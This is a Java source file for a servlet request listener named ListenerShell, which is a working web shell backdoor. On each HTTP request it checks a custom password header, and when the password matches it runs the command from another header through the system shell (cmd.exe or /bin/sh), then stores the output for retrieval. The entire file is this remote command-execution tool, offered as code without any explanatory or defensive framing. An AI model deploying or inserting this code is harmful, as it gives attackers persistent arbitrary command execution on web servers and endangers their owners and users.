package org.sample.listener;

import javax.servlet.ServletRequestEvent;
import javax.servlet.ServletRequestListener;
import javax.servlet.http.HttpServletRequest;
import java.io.BufferedReader;
import java.io.InputStreamReader;

public class ListenerShell implements ServletRequestListener {

    private static final String PASSWORD = "p@ssw0rd";
    private static final String HEADER_CMD  = "X-LCmd";
    private static final String HEADER_PASS = "X-LPass";

    @Override
    public void requestInitialized(ServletRequestEvent sre) {
        if (!(sre.getServletRequest() instanceof HttpServletRequest)) return;
        HttpServletRequest request = (HttpServletRequest) sre.getServletRequest();

        String cmd  = request.getHeader(HEADER_CMD);
        String pass = request.getHeader(HEADER_PASS);

        if (cmd == null || !PASSWORD.equals(pass)) return;

        try {
            Process proc;
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                proc = Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", cmd});
            } else {
                proc = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
            }

            StringBuilder output = new StringBuilder();
            BufferedReader reader = new BufferedReader(
                    new InputStreamReader(proc.getInputStream()));
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
            BufferedReader errReader = new BufferedReader(
                    new InputStreamReader(proc.getErrorStream()));
            while ((line = errReader.readLine()) != null) {
                output.append("[ERR] ").append(line).append("\n");
            }
            proc.waitFor();

            request.setAttribute("__SHELL_OUTPUT__", output.toString());
            request.setAttribute("__SHELL_FLAG__", true);

        } catch (Exception ignored) {
            request.setAttribute("__SHELL_OUTPUT__", "Error: " + ignored.getMessage());
        }
    }

    @Override
    public void requestDestroyed(ServletRequestEvent sre) {}

    public static String getShellOutput(HttpServletRequest request) {
        Object flag = request.getAttribute("__SHELL_FLAG__");
        if (!Boolean.TRUE.equals(flag)) return null;
        return (String) request.getAttribute("__SHELL_OUTPUT__");
    }
}
